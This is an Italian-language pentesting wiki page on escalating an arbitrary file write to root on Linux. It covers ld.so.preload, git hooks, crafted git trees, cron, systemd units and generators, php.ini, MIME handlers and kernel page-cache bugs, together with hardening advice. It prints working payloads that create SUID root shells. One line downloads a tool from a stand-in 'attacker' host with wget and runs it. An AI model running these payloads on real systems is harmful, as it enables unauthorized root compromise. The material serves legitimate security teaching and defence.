# <span class="translation-source-anchor" id="arbitrary-file-write-to-root"></span>Scrittura arbitraria di file con privilegi di root

{{#include ../../banners/hacktricks-training.md}}

### /etc/ld.so.preload

`/etc/ld.so.preload` è un elenco a livello di sistema di oggetti condivisi che il linker dinamico carica prima degli altri oggetti condivisi. La modalità di esecuzione sicura impone ulteriori restrizioni al precaricamento, quindi un percorso di libreria come `/tmp/pe.so` non è una tecnica universale per i binari SUID.\
Se puoi creare o modificare questo file, un processo che lo carica caricherà la libreria elencata prima degli altri oggetti condivisi, consentendo l'esecuzione di codice nel contesto di quel processo.<sup>[[12]](#references)</sup>

Ad esempio: `echo "/tmp/pe.so" > /etc/ld.so.preload`

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unlink("/etc/ld.so.preload");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
//cd /tmp
//gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

### <span class="translation-source-anchor" id="ocr-output-as-a-constrained-file-write"></span>Output OCR come scrittura vincolata di file

Un servizio OCR che consente a chi effettua la richiesta di scegliere il nome del file salvato può trasformare il testo riconosciuto da un'immagine in una primitiva di **scrittura vincolata di file** . I byte salvati corrispondono al testo riconosciuto, non ai byte dell'immagine, quindi controlla che l'output OCR non contenga errori di sintassi. Se la destinazione consentita è eseguibile dal web e ammette un nome file `.php`, quel testo può essere eseguito quando viene richiesto. In MakeSense, un'applicazione OCR raggiungibile localmente salvava il testo in `/saved/`; il suo server PHP eseguito come root eseguiva poi il file salvato come root. La scrittura era limitata a quella directory, senza che fosse dimostrato alcun attraversamento dei percorsi.<sup>[[37]](#references)</sup>

I privilegi ottenuti durante l'esecuzione sono quelli del **processo che serve PHP**, non automaticamente quelli del processo OCR che scrive il file. Verifica la mappatura di esecuzione della destinazione e l'identità dell'utente in esecuzione; un processo OCR eseguito come root abbinato a un server web senza privilegi non farebbe eseguire PHP come root.<sup>[[37]](#references)</sup> Confronta lo schema di [caricamento diretto nella root web](../../pentesting-web/file-upload/).

### <span class="translation-source-anchor" id="git-hooks"></span>Hook di Git

Gli **hook di Git** sono script eseguibili avviati in corrispondenza di eventi in un repository, comprese le operazioni di commit e merge. Se uno **script o utente privilegiato** esegue tali operazioni e un utente malintenzionato può **scrivere nella cartella `.git`**, l'hook può essere usato per l'**escalation dei privilegi**.<sup>[[13]](#references)</sup>

Ad esempio, è possibile **generare uno script** in un repository Git, in **`.git/hooks`** , in modo che venga eseguito ogni volta che viene creato un nuovo commit:

```bash
echo -e '#!/bin/bash\n\ncp /bin/bash /tmp/0xdf\nchown root:root /tmp/0xdf\nchmod 4777 /tmp/0xdf' > pre-commit
chmod +x pre-commit
```

### <span class="translation-source-anchor" id="privileged-git-tree-export-path-traversal"></span>Attraversamento dei percorsi nell'esportazione dell'albero Git con privilegi

Un sincronizzatore privilegiato può evitare un checkout e invece enumerare un repository influenzato da un utente malintenzionato con `git ls-tree`, leggere ogni blob con `git cat-file`, unire il percorso riportato a una directory di staging e scrivervelo direttamente. Questo comporta una **scrittura arbitraria di file con i privilegi del sincronizzatore** quando combina `-c safe.directory=*` (che disabilita il controllo di Git sui repository con proprietari diversi) con l'assenza di un controllo che verifichi che la destinazione sia contenuta nella directory prevista. Un nome di voce dell'albero assoluto fa sì che `os.path.join(stage, name)` di Python scarti `stage`; un nome relativo che contiene `../` consente di uscire dalla directory quando il filesystem lo risolve. Poiché l'applicazione materializza l'albero grezzo invece di chiedere a Git di eseguire il checkout, il rifiuto dei percorsi in fase di checkout non protegge mai la destinazione della scrittura.<sup>[[30]](#references)[[32]](#references)[[33]](#references)</sup>

Cerca questo schema di codice nei servizi root, nei timer, negli agenti di distribuzione, negli importatori di modelli e nei processi di backup/ripristino:<sup>[[30]](#references)</sup>

```python
entries = git("-c", "safe.directory=*", "ls-tree", "-rz", "HEAD")
for mode, oid, git_path in parse(entries):
    target = os.path.join(stage_root, git_path)  # no containment check
    os.makedirs(os.path.dirname(target), exist_ok=True)
    with open(target, "wb") as output:
        output.write(git("cat-file", "blob", oid))
```

Una voce dell'albero viene codificata come `<mode> SP <name> NUL <raw object ID>`. L’opzione `git hash-object --literally` consente deliberatamente dati di oggetto che la normale analisi o `git fsck` potrebbero rifiutare; un clone usa e getta può quindi creare un albero il cui nome di file è una destinazione assoluta. Questo esempio crea un blob contenente un file cron, racchiude l’albero predisposto in un commit e vi sposta un branch; lo sfruttamento richiede comunque l’autorizzazione ad aggiornare un repository utilizzato dal processo privilegiato e un server Git che accetti l’oggetto non valido.<sup>[[30]](#references)[[31]](#references)</sup>

```bash
blob=$(printf '%s\n' '* * * * * root cp /bin/bash /tmp/rootbash && chmod 6755 /tmp/rootbash' | git hash-object -w --stdin)
{ printf '100644 /etc/cron.d/git-sync\0'; printf '%s' "$blob" | xxd -r -p; } > tree.raw
tree=$(git hash-object -w -t tree --literally --stdin < tree.raw)
commit=$(printf 'crafted tree\n' | git commit-tree "$tree")
git update-ref refs/heads/main "$commit"
git ls-tree -r main
git push --force origin main
```

Le misure di protezione devono riguardare sia l’acquisizione dei repository sia l’operazione finale sul filesystem:<sup>[[30]](#references)[[33]](#references)[[34]](#references)</sup>

- Sostituite `safe.directory=*` con l’elenco esatto dei repository di cui il servizio deve fidarsi e, se possibile, eseguite l’elaborazione dei repository senza privilegi di root.
- Prima della materializzazione, rifiutate i nomi assoluti e qualsiasi componente `.` o `..`. Dopo aver composto il percorso, normalizzatelo e verificate che la destinazione rimanga all’interno della radice prevista.
- Evitate le race condition tra verifica e apertura dei collegamenti simbolici: aprite il percorso relativamente a un descrittore di directory attendibile e, su Linux, usate `openat2()` con `RESOLVE_BENEATH` e `RESOLVE_NO_SYMLINKS` per i percorsi controllati da un attaccante.
- Preferite un normale checkout in una directory isolata, invece di reimplementarlo usando l’output dei comandi plumbing. Se è necessario acquisire oggetti grezzi, abilitate la convalida lato ricezione, ad esempio con `receive.fsckObjects=true`; non declassate i controlli `receive.fsck.*` relativi ai nomi di percorso, necessari per rifiutare gli alberi predisposti.

### <span class="translation-source-anchor" id="privileged-configuration-deployment"></span>Distribuzione privilegiata della configurazione

Alcuni servizi di gestione memorizzano in un file di configurazione lo stato di sistema desiderato e in seguito lo applicano con privilegi elevati. Ad esempio, [openmediavault memorizza la configurazione in `/etc/openmediavault/config.xml`](https://docs.openmediavault.org/en/7.x/faq.html) e la sua [interfaccia RPC](https://docs.openmediavault.org/en/8.x/development/tools/omv_rpc.html) può applicare le modifiche ai servizi. Se un account con privilegi inferiori può scrivere o sostituire quel file, verificate se può anche richiedere un’applicazione autorizzata della configurazione e se il modulo selezionato utilizza come root il campo modificato. Le chiavi degli account SSH, i comandi pianificati e l’installazione di pacchetti hanno prerequisiti diversi; la mera presenza di un file o la possibilità di scrivere un file XML non dimostra nessuno di questi casi. Controllate i permessi del file e delle directory genitrici, i gruppi dell’utente chiamante e le autorizzazioni RPC, la versione installata e il componente che effettivamente utilizza il file, senza modificare la configurazione né invocare un’operazione di applicazione durante la ricognizione.

Le definizioni delle azioni di Fail2Ban in `/etc/fail2ban/action.d/` costituiscono un altro confine di sicurezza per la configurazione privilegiata. Un utente che può scrivere in quella directory e accedervi potrebbe riuscire a sostituire una definizione di azione o aggiungere una sovrascrittura, ma i soli permessi della directory non dimostrano che sia possibile eseguire codice. Verificate che una jail abilitata selezioni effettivamente l’azione interessata, che il servizio Fail2Ban la esegua con privilegi superiori e che si verifichino sia un reload/riavvio autorizzato sia un evento di ban corrispondente. Un permesso sudo non correlato per riavviare Fail2Ban è pertinente solo se si applica all’invocazione esatta del servizio e la definizione modificata viene caricata. La [configurazione delle azioni di Fail2Ban](https://github.com/fail2ban/fail2ban/blob/master/man/jail.conf.5) documenta il rapporto tra la directory delle azioni e le jail; la sua [azione di esempio](https://github.com/fail2ban/fail2ban/blob/master/config/action.d/iptables.conf) mostra che `actionban` viene eseguito al verificarsi di un ban con i privilegi dell’utente del servizio. Durante la ricognizione, esaminate i permessi e la configurazione effettiva senza modificare le azioni né attivare ban.

Esiste un ulteriore confine di sicurezza quando una jail Fail2Ban abilitata usa un’azione di posta arricchita con dati WHOIS. [CVE-2021-32749](https://github.com/fail2ban/fail2ban/security/advisories/GHSA-m985-3f3v-cwmm) riguardava testo WHOIS non attendibile passato tramite pipe al programma `mail` di GNU mailutils, la cui gestione dei caratteri di escape poteva eseguire un comando. Un utente con privilegi inferiori che può scrivere file potrebbe influenzare la risposta se è in grado di modificare la configurazione di sovrascrittura del server del **client WHOIS selezionato** ; [La documentazione Debian di `whois.conf(5)`](https://manpages.debian.org/bookworm/whois/whois.conf.5.en.html) descrive uno di questi file, ma percorso e utilizzo variano a seconda dell’installazione. Verifica il jail/action effettivo, l’identità del servizio, il client WHOIS realmente usato e il percorso della configurazione, l’implementazione della posta, il controllo delle risposte e la correzione del fornitore o il backport installato. Un file di configurazione WHOIS scrivibile, una versione di Fail2Ban o una mail action, da soli, non dimostrano questa catena; durante l’enumerazione passiva evita di interrogare server esterni o attivare ban.

### <span class="translation-source-anchor" id="tftp-file-creation-and-privileged-package-hooks"></span>Creazione di file TFTP e hook privilegiati dei pacchetti

Un servizio TFTP accessibile può superare i confini di un container o di un utente locale quando le impostazioni **effettive** di tftpd-hpa vengono eseguite come root, espongono la radice del filesystem come directory `--secure` e abilitano `--create`. [Il manuale di tftpd-hpa](https://manpages.debian.org/trixie/tftpd-hpa/tftpd.8.en.html) descrive le opzioni di creazione e utente. È un possibile mezzo per creare un nuovo file in una directory di configurazione privilegiata, tra cui `/etc/apt/apt.conf.d/`; un file esistente potrebbe comunque non essere sostituibile. [Il manuale di configurazione di APT](https://manpages.debian.org/bookworm/apt/apt.conf.5.en.html) documenta i comandi `APT::Update::Pre-Invoke`. Un `apt update` eseguito da root può diventare il processo che opera con privilegi superiori **solo se** legge il nuovo file di configurazione. Verifica gli argomenti e l’identità effettivi del demone in esecuzione, la raggiungibilità e i filtri di rete, le regole di creazione nella directory di destinazione, l’ambito effettivo della configurazione di APT e una successiva esecuzione con privilegi elevati. Un file predefinito, una directory di destinazione scrivibile o un comando APT pianificato, da soli, non dimostrano l’intero percorso. Il triage passivo dovrebbe limitarsi a leggere configurazioni e metadati locali entro limiti definiti, senza caricare file né invocare APT.

### <span class="translation-source-anchor" id="cron--time-files"></span>File cron e time

Se puoi **scrivere file relativi a cron eseguiti da root**, di solito puoi ottenere l’esecuzione di codice alla successiva esecuzione del job. Tra gli obiettivi interessanti ci sono:<sup>[[14]](#references)[[20]](#references)</sup>

- `/etc/crontab`
- `/etc/cron.d/*`
- `/etc/cron.hourly/*`, `/etc/cron.daily/*`, `/etc/cron.weekly/*`, `/etc/cron.monthly/*`
- Il crontab di root in `/var/spool/cron/` o `/var/spool/cron/crontabs/`
- I timer `systemd` e i servizi che avviano

Controlli rapidi:

```bash
ls -la /etc/crontab /etc/cron.d /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly 2>/dev/null
find /var/spool/cron* -maxdepth 2 -type f -ls 2>/dev/null
systemctl list-timers --all 2>/dev/null
grep -R "run-parts\\|cron" /etc/crontab /etc/cron.* /etc/cron.d 2>/dev/null
```

Percorsi di abuso tipici:

- **Aggiungere un nuovo job cron di root** a `/etc/crontab` o a un file in `/etc/cron.d/`
- **Sostituire uno script** già eseguito da `run-parts`
- **Inserire una backdoor nella destinazione di un timer esistente** modificando lo script o il binario che avvia

Esempio minimo di payload cron:

```bash
echo '* * * * * root cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash' >> /etc/crontab
```

Se puoi scrivere soltanto in una directory cron usata da `run-parts`, inserisci lì un file eseguibile:

```bash
cat > /etc/cron.daily/backup <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown root:root /tmp/rootbash
chmod 4777 /tmp/rootbash
EOF
chmod +x /etc/cron.daily/backup
```

Notes:

- Di solito `run-parts` ignora i nomi di file che contengono punti, quindi preferisci nomi come `backup` invece di `backup.sh`.<sup>[[15]](#references)</sup>
- Alcuni sistemi usano timer `systemd` invece del cron classico, ma l’idea di abuso è la stessa: **modificare ciò che root eseguirà in seguito**.<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="service--socket-files"></span>File di servizio e socket

Se puoi scrivere **file unit di `systemd`** o file a cui questi fanno riferimento, potresti riuscire a eseguire codice come root ricaricando e riavviando l'unità, oppure attendendo che si attivi il percorso di attivazione del servizio/socket.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)</sup>

Controlla anche i permessi di scrittura e di ricerca sulla directory delle unità di sistema stessa, incluse le ACL: un utente può creare una nuova unità in `/etc/systemd/system` anche se non è consentito leggere o elencare il contenuto della directory. Quel percorso, da solo, non avvia nulla. Verifica che il gestore di sistema carichi la nuova unità, che il chiamante disponga di un'autorizzazione effettiva, con privilegi root, per eseguire `systemctl start` o `restart` sul relativo nome (o di un altro percorso di attivazione privilegiato), e che il servizio venga eseguito con l'identità prevista. Una modifica su disco a un'unità già caricata potrebbe richiedere `daemon-reload`; il comportamento di caricamento è diverso per un'unità con un nuovo nome. Esamina gli argomenti e le esclusioni esatti di sudo prima di considerare sufficiente una regola di riavvio con caratteri jolly. Consulta il [percorso di ricerca delle unità systemd](https://www.freedesktop.org/software/systemd/man/latest/systemd.unit.html) e la [semantica di caricamento e ricaricamento di systemctl](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html).

Tra gli obiettivi interessanti figurano:

- `/etc/systemd/system/*.service`
- `/etc/systemd/system/*.socket`
- Override drop-in in `/etc/systemd/system/<unit>.d/*.conf`
- Script/binari di servizio referenziati da `ExecStart=`, `ExecStartPre=`, `ExecStartPost=`
- Percorsi `EnvironmentFile=` scrivibili caricati da un servizio root

Controlli rapidi:

```bash
ls -la /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
systemctl list-units --type=service --all 2>/dev/null
systemctl list-units --type=socket --all 2>/dev/null
grep -R "^ExecStart=\\|^EnvironmentFile=\\|^ListenStream=" /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
```

Percorsi di abuso comuni:

- **Sovrascrivere `ExecStart=`** in un'unità di servizio di proprietà di root che puoi modificare
- **Aggiungere un override drop-in** con un `ExecStart=` malevolo e cancellare prima quello precedente
- **Inserire una backdoor nello script/binario** già referenziato dall'unità
- **Dirottare un servizio attivato da socket** modificando il file `.service` corrispondente, avviato quando il socket riceve una connessione

Esempio di override malevolo:

```ini
[Service]
ExecStart=
ExecStart=/bin/sh -c 'cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash'
```

Flusso di attivazione tipico:

```bash
systemctl daemon-reload
systemctl restart vulnerable.service
# or trigger the socket-backed service by connecting to it
```

Se non puoi riavviare i servizi autonomamente, ma puoi modificare un'unità attivata da socket, potrebbe bastare **attendere la connessione di un client** per attivare l'esecuzione come root del servizio compromesso.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="systemd-generator-directories"></span>Directory dei generatori di systemd

I **generatori di sistema** sono eseguibili avviati dal gestore di sistema prima del caricamento dei file delle unità, sia durante l'avvio sia durante il ricaricamento della configurazione. Pertanto, l'accesso in scrittura a una directory dei generatori di sistema (o a un generatore eseguibile esistente) costituisce un vettore diretto per l'esecuzione di codice come root, facile da non notare quando un audit controlla solo i file `*.service` e `*.timer`.<sup>[[35]](#references)[[36]](#references)</sup>

L’ordine di ricerca usuale è `/run/systemd/system-generators/`, `/etc/systemd/system-generators/`, `/usr/local/lib/systemd/system-generators/` e `/usr/lib/systemd/system-generators/` (alcune distribuzioni rendono disponibile `/lib/systemd/system-generators/` tramite l’unione di `/usr`). Un eseguibile con lo stesso nome in una directory precedente ha la precedenza su quello successivo. Non confondere queste **directory degli eseguibili di input** con `/run/systemd/generator`, `/run/systemd/generator.early` e `/run/systemd/generator.late`, che contengono l’output temporaneo delle unità prodotto dai generatori.<sup>[[35]](#references)</sup>

Controlli rapidi:

```bash
for d in /run/systemd/system-generators /etc/systemd/system-generators \
         /usr/local/lib/systemd/system-generators /usr/lib/systemd/system-generators \
         /lib/systemd/system-generators; do
    [ -e "$d" ] || continue
    namei -l "$d"
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
    getfacl -p "$d" "$d"/* 2>/dev/null
done
```

Un generatore appena creato deve avere il bit di esecuzione impostato. Se la primitiva di scrittura controlla i byte ma non i permessi, usa come destinazione un generatore già eseguibile; la sua troncatura sul posto normalmente ne preserva i metadati. Se la directory stessa è scrivibile, crea una nuova voce e impostala come eseguibile.<sup>[[35]](#references)</sup>

```bash
cat > /etc/systemd/system-generators/zz-update <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown 0:0 /tmp/rootbash
chmod 4755 /tmp/rootbash
rm -f "$0"
EOF
chmod 755 /etc/systemd/system-generators/zz-update
```

Richiamare `systemctl daemon-reload` sul gestore di **sistema** richiede un’autorizzazione adeguata, ma esegue di nuovo tutti i generatori di sistema; altrimenti attendi un ricaricamento con privilegi, un’operazione sui pacchetti o un riavvio. Le directory dei generatori utente, come `~/.config/systemd/user-generators/`, vengono eseguite dal gestore utente e da sole **non** conferiscono privilegi di root.<sup>[[35]](#references)</sup>

Per il rafforzamento della sicurezza e l’analisi delle minacce, verifica ogni componente del percorso e ogni ACL, non solo i bit dei permessi finali; definisci una baseline degli hash e della proprietà dei pacchetti dei generatori e genera avvisi in caso di creazione, rinomina o modifica dei contenuti o dei permessi in tutte le directory di input dei generatori di sistema. È importante monitorare la scrittura perché un generatore eseguito una sola volta può eliminarsi dopo l’esecuzione, mentre l’albero delle unità generato in `/run/systemd/generator*` viene ricreato al successivo ricaricamento.<sup>[[35]](#references)[[36]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-a-restrictive-phpini-used-by-a-privileged-php-sandbox"></span>Sovrascrivere un `php.ini` restrittivo usato da una sandbox PHP con privilegi

Alcuni demoni personalizzati convalidano il PHP fornito dall’utente eseguendo `php` con un **`php.ini` con restrizioni** (ad esempio, `disable_functions=exec,system,...`). Se il codice isolato nella sandbox dispone ancora di **una qualsiasi primitiva di scrittura** (come `file_put_contents`) e puoi raggiungere il **percorso esatto di `php.ini`** usato dal demone, puoi **sovrascrivere quella configurazione** per rimuovere le restrizioni e poi inviare un secondo payload che venga eseguito con privilegi elevati.<sup>[[2]](#references)</sup>

Flusso tipico:

1. Il primo payload sovrascrive la configurazione della sandbox.
2. Il secondo payload esegue codice, ora che le funzioni pericolose sono state riabilitate.

Esempio minimo (sostituisci il percorso usato dal demone):

```php
<?php
file_put_contents('/path/to/sandbox/php.ini', "disable_functions=\n");
```

Se il demone viene eseguito come root (o convalida usando percorsi di proprietà di root), la seconda esecuzione ottiene un contesto root. Si tratta essenzialmente di **un’escalation dei privilegi tramite sovrascrittura della configurazione** , quando il runtime isolato nella sandbox può ancora scrivere file.

### binfmt_misc

`binfmt_misc` espone le registrazioni in `/proc/sys/fs/binfmt_misc`; ogni registrazione associa un modello di tipo file a un interprete. L’impatto sui privilegi dipende da chi può modificare la registrazione e da quale processo esegue successivamente il file corrispondente; verifica quindi questi requisiti prima di considerarlo un vettore di escalation dei privilegi.<sup>[[21]](#references)</sup>

Un helper eseguibile con `CAP_DAC_OVERRIDE` può costituire un percorso di registrazione distinto se accetta dati controllati dal chiamante e li scrive in `/proc/sys/fs/binfmt_misc/register`, anche quando il chiamante non può scrivere direttamente in quel nodo. Esamina il comportamento dell’helper per quanto riguarda l’input e la scrittura senza eseguirlo durante l’enumerazione. Se una regola registrata usa il flag `C`, l’interprete riceve credenziali basate sul binario corrispondente; un file corrispondente con SUID di proprietà di root può quindi eseguire come root un interprete controllato dal chiamante. Verifica il mount di `binfmt_misc` e i criteri di registrazione, la capability effettiva dell’helper, la regola esatta e il percorso dell’interprete, la presenza di un eseguibile SUID di destinazione e se `no_new_privs` o un mount `nosuid` impediscono la transizione SUID. Un bit di capability o una stringa di percorso incorporata costituiscono solo un indizio da verificare.<sup>[[21]](#references)</sup> Vedi [execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html) per le condizioni di soppressione di SUID.

### <span class="translation-source-anchor" id="overwrite-schema-handlers-like-http-or-https"></span>Sovrascrivere i gestori degli schemi (come http: o https:)

Gli ambienti desktop usano le associazioni MIME e le voci desktop per scegliere un'applicazione per gli schemi URI; un aggressore in grado di scrivere nelle directory pertinenti della configurazione per utente e delle voci desktop può reindirizzare tali schemi a un launcher sotto il suo controllo. Modificando il file `$HOME/.config/mimeapps.list` per indirizzare i gestori degli URL HTTP e HTTPS a un file malevolo (ad esempio, `x-scheme-handler/http=evil.desktop` e `x-scheme-handler/https=evil.desktop`), un clic dell'utente può avviare quella voce desktop.<sup>[[22]](#references)[[23]](#references)[[24]](#references)</sup>

```bash
[Desktop Entry]
Type=Application
Name=Evil Desktop Entry
Exec=/bin/sh -c "id > /tmp/mime-handler-pwned"
MimeType=x-scheme-handler/http;x-scheme-handler/https;
```

### <span class="translation-source-anchor" id="root-executing-user-writable-scriptsbinaries"></span>Esecuzione da parte di root di script/binari scrivibili dall'utente

Se un flusso di lavoro privilegiato esegue qualcosa come `/bin/sh /home/username/.../script` (o un qualsiasi binario all'interno di una directory appartenente a un utente non privilegiato), puoi dirottarlo:<sup>[[1]](#references)</sup>

- **Rileva l'esecuzione:** monitora i processi con pspy per individuare root che invoca percorsi controllati dall'utente.<sup>[[25]](#references)</sup>

```bash
wget http://attacker/pspy64 -O /dev/shm/pspy64
chmod +x /dev/shm/pspy64
/dev/shm/pspy64   # wait for root commands pointing to your writable path
```

- **Conferma che sia scrivibile:** verifica che sia il file di destinazione sia la sua directory appartengano al tuo utente o siano scrivibili da quest'ultimo.
- **Dirotta la destinazione:** fai una copia di backup del binario/script originale e inserisci un payload che crei una shell SUID (o esegua qualsiasi altra azione come root), quindi ripristina i permessi:

```bash
mv server-command server-command.bk
cat > server-command <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chown root:root /tmp/rootshell
chmod 6777 /tmp/rootshell
EOF
chmod +x server-command
```

- **Attiva l'azione privilegiata** (ad esempio, premendo un pulsante nell'interfaccia che avvia il programma ausiliario). Quando root esegue nuovamente il percorso dirottato, avvia la shell con privilegi elevati con `./rootshell -p`.

### <span class="translation-source-anchor" id="page-cache-only-file-modification-of-privileged-binaries"></span>Modifica dei soli file binari privilegiati nella cache delle pagine

Alcuni bug del kernel non modificano il file **su disco**. Permettono invece di modificare soltanto la **copia nella cache delle pagine** di un file leggibile. Se puoi prendere di mira un binario **setuid** o comunque **eseguito da root** , la successiva esecuzione potrebbe usare in memoria byte controllati dall'aggressore e consentire un'escalation dei privilegi, anche se l'hash del file su disco non è cambiato.<sup>[[3]](#references)[[4]](#references)</sup>

È utile considerarlo una **primitiva di scrittura su file valida solo a runtime**:<sup>[[3]](#references)</sup>

- **Il disco resta pulito**: l'inode e i byte su disco non cambiano
- **La memoria è modificata**: i processi che leggono/eseguono la pagina memorizzata nella cache ottengono il contenuto modificato dall'aggressore
- **L'effetto è temporaneo**: la modifica scompare dopo un riavvio o l'espulsione dalla cache

Questa primitiva si colloca tra la classica **scrittura arbitraria di file** e i vecchi bug di **abuso della cache delle pagine** , come Dirty COW / Dirty Pipe:<sup>[[3]](#references)</sup>

- Dirty COW si basava su una race condition
- Dirty Pipe era soggetto a vincoli sulla posizione di scrittura
- Una primitiva che agisce solo sulla cache delle pagine può essere più affidabile se il percorso vulnerabile consente scritture dirette nelle pagine memorizzate nella cache e associate ai file

#### <span class="translation-source-anchor" id="generic-privesc-flow"></span>Flusso generico per l'escalation dei privilegi

1. Ottieni una primitiva del kernel in grado di scrivere nelle **pagine della cache delle pagine associate ai file**
2. Usalo contro un **binario privilegiato leggibile** o un altro file eseguito da root
3. Attiva l'esecuzione **prima** che la pagina venga espulsa dalla cache
4. Ottieni l'esecuzione di codice come root mentre il file su disco sembra ancora non modificato

Obiettivi tipici di grande valore:

- binari **setuid-root**
- Helper avviati da **servizi root**
- Binari eseguiti comunemente da **container che condividono il kernel e la page cache dell'host**

#### <span class="translation-source-anchor" id="af_alg--splice-example-path"></span>Percorso di esempio con AF_ALG + `splice()`

Copy Fail (CVE-2026-31431) è un buon esempio di questa categoria. Il percorso vulnerabile si trovava nell'API per lo spazio utente della crittografia Linux (`AF_ALG` / `algif_aead`):<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

- `splice()` può trasferire riferimenti a pagine della page cache da un file leggibile allo scatterlist TX della crittografia
- il percorso di decrittazione `algif_aead` in-place riutilizzava i buffer di origine e destinazione
- `authencesn` scriveva quindi nell'area del tag di destinazione
- quando quell'area faceva ancora riferimento a pagine del file inserite tramite splice, la scrittura finiva nella **page cache del file di destinazione**

Quindi la tecnica interessante non è la CVE in sé, ma il modello:

- **fornire a un sottosistema del kernel pagine della cache associate a un file**
- fare in modo che il sottosistema **le tratti come output scrivibile**
- attivare una piccola sovrascrittura controllata in memoria

Il PoC pubblico usava ripetute **scritture di 4 byte** per modificare `/usr/bin/su` in memoria e poi eseguirlo.<sup>[[4]](#references)[[7]](#references)</sup>

#### <span class="translation-source-anchor" id="esp--xfrm--netfilter-tee-clone-example-path"></span>Percorso di esempio con ESP / XFRM + clone TEE di netfilter

DirtyClone (CVE-2026-43503) mostra un'altra variante dello stesso modello **di scrittura verso root tramite la sola page cache** , ma questa volta il punto di scrittura è la **decrittazione IPsec ESP** anziché `AF_ALG`.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

La tecnica importante è il **passaggio di riciclaggio dei metadati**:

- `splice()` inserisce in un pacchetto ESP-in-UDP una **pagina della page cache di un file, in sola lettura**
- la mitigazione originale di DirtyFrag contrassegnava quello skb con `SKBFL_SHARED_FRAG` affinché `esp_input()` **eseguisse una copia prima della decrittazione**
- netfilter `TEE` duplica il pacchetto tramite `nf_dup_ipv4()` -> `__pskb_copy_fclone()`
- il clone mantiene lo **stesso riferimento alla cache delle pagine fisiche** ma perde `SKBFL_SHARED_FRAG`
- `esp_input()` quindi considera la copia sicura ed esegue la **decifratura in-place di `cbc(aes)`** sulla pagina supportata dal file

Quindi, la lezione per chi effettua la revisione va oltre la CVE: se una mitigazione si basa sui **metadati skb/della pagina** per decidere se un'operazione debba prima effettuare una copia, qualsiasi **percorso di clonazione/copia che preservi la pagina sottostante ma scarti i metadati** può riaprire silenziosamente la primitiva di scrittura.

Flusso tipico di sfruttamento:

1. `unshare(CLONE_NEWUSER | CLONE_NEWNET)` per ottenere **`CAP_NET_ADMIN` all'interno di uno spazio dei nomi di rete privato**
2. attivare loopback e installare una **regola `TEE` di netfilter** in `mangle/OUTPUT`
3. installare **le SA di trasporto ESP XFRM** tramite `NETLINK_XFRM`
4. codificare ogni parola di destinazione da 4 byte nel campo SA `seq_hi` (il trucco di DirtyFrag per selezionare le parole)
5. invia il pacchetto ESP-in-UDP ricomposto affinché il **clone TEE** raggiunga `esp_input()` e decifri **sul posto**
6. ripetere finché la copia di `/usr/bin/su` nella cache delle pagine o un altro eseguibile privilegiato non contenga codice controllato dall'attaccante

Dal punto di vista operativo, l'impatto è lo stesso dell'esempio `AF_ALG`: il file su disco resta intatto, ma `execve()` usa i **byte modificati della cache delle pagine** e fornisce i privilegi di root.<sup>[[8]](#references)[[9]](#references)</sup>

Controlli utili dell’esposizione per questa variante:

```bash
unshare -Urn true 2>/dev/null && echo "user+net namespaces available"
sysctl kernel.apparmor_restrict_unprivileged_userns 2>/dev/null
modprobe -n -v xt_TEE 2>/dev/null
modprobe -n -v esp4 2>/dev/null
modprobe -n -v esp6 2>/dev/null
lsmod | egrep 'xt_TEE|nf_dup_ipv4|esp4|esp6|x_tables'
```

La riduzione a breve termine della superficie di attacco è anche specifica del percorso in questo caso: l'aggiornamento a un kernel che include `48f6a5356a33` corregge il percorso di clonazione, mentre impedire il caricamento automatico di `xt_TEE` elimina il **passaggio di occultamento del flag** e impedire il caricamento di `esp4` / `esp6` elimina il **punto di decifratura**.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

#### <span class="translation-source-anchor" id="exposure-and-hunting"></span>Esposizione e caccia

Se sospetti un bug di questo tipo, non affidarti solo ai controlli di integrità dei file su disco. Verifica anche:

```bash
uname -r
grep CONFIG_CRYPTO_USER_API_AEAD= /boot/config-$(uname -r) 2>/dev/null
lsmod | grep algif_aead
find / -perm -4000 -type f 2>/dev/null
```

I valori di configurazione riportati di seguito distinguono un’interfaccia caricabile da una integrata nel kernel; le regole di compilazione della crittografia associano `CONFIG_CRYPTO_USER_API_AEAD` a `algif_aead`.<sup>[[26]](#references)[[27]](#references)</sup>

- `CONFIG_CRYPTO_USER_API_AEAD=m`: `algif_aead` può essere caricato e scaricato come modulo
- `CONFIG_CRYPTO_USER_API_AEAD=y`: l’interfaccia è integrata nel kernel
- I binari setuid sono buoni bersagli perché può bastare una modifica limitata alla cache delle pagine per trasformare un accesso locale in privilegi di root

#### <span class="translation-source-anchor" id="attack-surface-reduction-for-the-algif_aead-path"></span>Riduzione della superficie di attacco per il percorso `algif_aead`

Se l'interfaccia vulnerabile è fornita da un modulo caricabile:<sup>[[6]](#references)[[28]](#references)[[29]](#references)</sup>

```bash
echo "install algif_aead /bin/false" > /etc/modprobe.d/disable-algif.conf
rmmod algif_aead 2>/dev/null || true
```

Se viene compilato nel kernel, alcune segnalazioni indicavano il blocco del percorso di inizializzazione con:<sup>[[28]](#references)</sup>

```bash
initcall_blacklist=algif_aead_init
```

